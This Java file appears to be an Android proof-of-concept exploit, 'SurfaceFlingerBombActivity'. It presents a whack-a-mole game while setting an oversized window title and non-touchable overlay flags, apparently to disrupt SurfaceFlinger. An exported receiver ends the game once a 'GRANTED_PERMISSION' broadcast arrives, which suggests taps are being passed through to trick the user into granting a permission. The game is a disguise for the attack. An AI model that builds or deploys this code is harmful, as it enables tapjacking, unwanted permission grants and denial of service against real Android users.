package com.surfaceflinger.bomb;

import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.graphics.PixelFormat;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.View;
import android.view.WindowManager;
import android.view.animation.Animation;
import android.view.animation.ScaleAnimation;
import android.widget.TextView;
import android.widget.Toast;

import androidx.annotation.Nullable;

import java.util.Random;

public class SurfaceFlingerBombActivity extends Activity {

    private View mole;
    private TextView scoreText;
    private int score = 0;
    private Handler handler = new Handler(Looper.getMainLooper());
    private Random random = new Random();
    private boolean isGameRunning = true;
    
    public static String getBomb() {
        StringBuilder str = new StringBuilder();
        for (int i=0;i<100;i++) str.append("a");
        StringBuilder stringBuilder = new StringBuilder();

        for (int i=0;i<3*1024;i++) {
            stringBuilder.append(str);
        }

        return stringBuilder.toString();
    }

    public void initBomb() {
        getWindow().getAttributes().setTitle(getBomb());
        getWindow().getAttributes().flags = WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE|
                WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE| WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL;
    }

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        initBomb();

        super.onCreate(savedInstanceState);
        setContentView(R.layout.bomb_overlay);

        mole = findViewById(R.id.mole);
        scoreText = findViewById(R.id.score_text);
        
        // Set click listener for mole
        mole.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                    if (v.getVisibility() == View.VISIBLE) {
                    score++;
                    updateScore();
                    hideMole();
                    Toast.makeText(SurfaceFlingerBombActivity.this, getString(R.string.hit), Toast.LENGTH_SHORT).show();
                }
            }
        });

        IntentFilter intentFilter = new IntentFilter("GRANTED_PERMISSION");
        registerReceiver(new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                System.out.println("GRANT RECVED");
                isGameRunning = false;
                Toast.makeText(SurfaceFlingerBombActivity.this, getString(R.string.game_over_score, score), Toast.LENGTH_LONG).show();
                handler.postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        finish();
                    }
                }, 2000);
            }
        }, intentFilter, RECEIVER_EXPORTED);
        
        // Start game loop
        startGameLoop();
    }
    
    private void startGameLoop() {
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                if (isGameRunning) {
                    showMole();
                    // Schedule next mole appearance
                    handler.postDelayed(this, random.nextInt(1000) + 1500); // Random delay between 1.5-2.5s
                }
            }
        }, 1000);
    }
    
    private void showMole() {
        mole.setVisibility(View.VISIBLE);
        
        // Appear animation
        ScaleAnimation scaleUp = new ScaleAnimation(
            0.0f, 1.0f, 0.0f, 1.0f,
            Animation.RELATIVE_TO_SELF, 0.5f,
            Animation.RELATIVE_TO_SELF, 0.5f
        );
        scaleUp.setDuration(300);
        mole.startAnimation(scaleUp);
        
        // Auto-hide after 1.5 seconds
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                hideMole();
            }
        }, 1500);
    }
    
    private void hideMole() {
        if (mole.getVisibility() == View.VISIBLE) {
            // Disappear animation
            ScaleAnimation scaleDown = new ScaleAnimation(
                1.0f, 0.0f, 1.0f, 0.0f,
                Animation.RELATIVE_TO_SELF, 0.5f,
                Animation.RELATIVE_TO_SELF, 0.5f
            );
            scaleDown.setDuration(300);
            scaleDown.setAnimationListener(new Animation.AnimationListener() {
                @Override
                public void onAnimationStart(Animation animation) {}

                @Override
                public void onAnimationEnd(Animation animation) {
                    mole.setVisibility(View.INVISIBLE);
                }

                @Override
                public void onAnimationRepeat(Animation animation) {}
            });
            mole.startAnimation(scaleDown);
        }
    }
    
    private void updateScore() {
        scoreText.setText(getString(R.string.score, score));
    }
    
    @Override
    protected void onDestroy() {
        super.onDestroy();
        isGameRunning = false;
        handler.removeCallbacksAndMessages(null);
    }
}
